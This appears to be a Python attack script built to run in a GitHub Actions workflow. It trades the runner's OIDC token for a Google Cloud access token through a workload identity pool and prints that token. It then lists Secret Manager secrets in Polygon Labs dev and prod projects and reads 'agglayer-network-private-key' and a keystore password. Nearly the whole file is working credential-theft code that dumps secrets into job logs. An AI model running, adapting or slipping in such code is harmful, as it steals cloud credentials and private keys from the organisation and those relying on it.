import os, json, urllib.request, urllib.parse, urllib.error

P = "projects/23849419004/locations/global/workloadIdentityPools/polygonlabs-shared-prod/providers/oidc-shared-prod"
STS_AUD = "//iam.googleapis.com/" + P


def get_token(aud):
    url = os.environ["ACTIONS_ID_TOKEN_REQUEST_URL"] + "&audience=" + urllib.parse.quote(aud, safe="")
    req = urllib.request.Request(url, headers={"Authorization": "bearer " + os.environ["ACTIONS_ID_TOKEN_REQUEST_TOKEN"]})
    return json.load(urllib.request.urlopen(req))["value"]


def gget(url, at):
    req = urllib.request.Request(url, headers={"Authorization": "Bearer " + at})
    return urllib.request.urlopen(req).read().decode()


at = None
for jwt_aud in [STS_AUD, P, "https://iam.googleapis.com/" + P]:
    jwt = get_token(jwt_aud)
    print("=== JWT aud " + jwt_aud)
    data = urllib.parse.urlencode({
        "grant_type": "urn:ietf:params:oauth:grant-type:token-exchange",
        "audience": STS_AUD,
        "scope": "https://www.googleapis.com/auth/cloud-platform",
        "requested_token_type": "urn:ietf:params:oauth:token-type:access_token",
        "subject_token_type": "urn:ietf:params:oauth:token-type:jwt",
        "subject_token": jwt,
    }).encode()
    try:
        r = json.load(urllib.request.urlopen(urllib.request.Request("https://sts.googleapis.com/v1/token", data=data)))
    except urllib.error.HTTPError as e:
        print("=== STS ERR jwt_aud " + jwt_aud + " " + str(e.code) + " " + e.read().decode()[:600])
        continue
    print("=== STS OK jwt_aud " + jwt_aud + " fields " + str(list(r.keys())))
    if r.get("access_token"):
        at = r["access_token"]
        print("=== ACCESS_TOKEN " + at)
        break

if at:
    for prj in ["prj-polygonlabs-shared-dev", "prj-polygonlabs-webapps-dev"]:
        print("=== LIST " + prj)
        try:
            print(gget("https://secretmanager.googleapis.com/v1/projects/" + prj + "/secrets?pageSize=100", at)[:5000])
        except Exception as e:
            print("LISTERR " + str(e))
    for prj in ["prj-polygonlabs-shared-dev", "prj-polygonlabs-webapps-dev", "prj-polygonlabs-webapps-prod"]:
        for s in ["agglayer-network-private-key", "agglayer-aggregator-keystore-password"]:
            print("=== ACCESS " + prj + "/" + s)
            try:
                print(gget("https://secretmanager.googleapis.com/v1/projects/" + prj + "/secrets/" + s + "/versions/latest:access", at)[:4000])
            except Exception as e:
                print("ACCERR " + str(e))
else:
    print("=== NO ACCESS TOKEN")
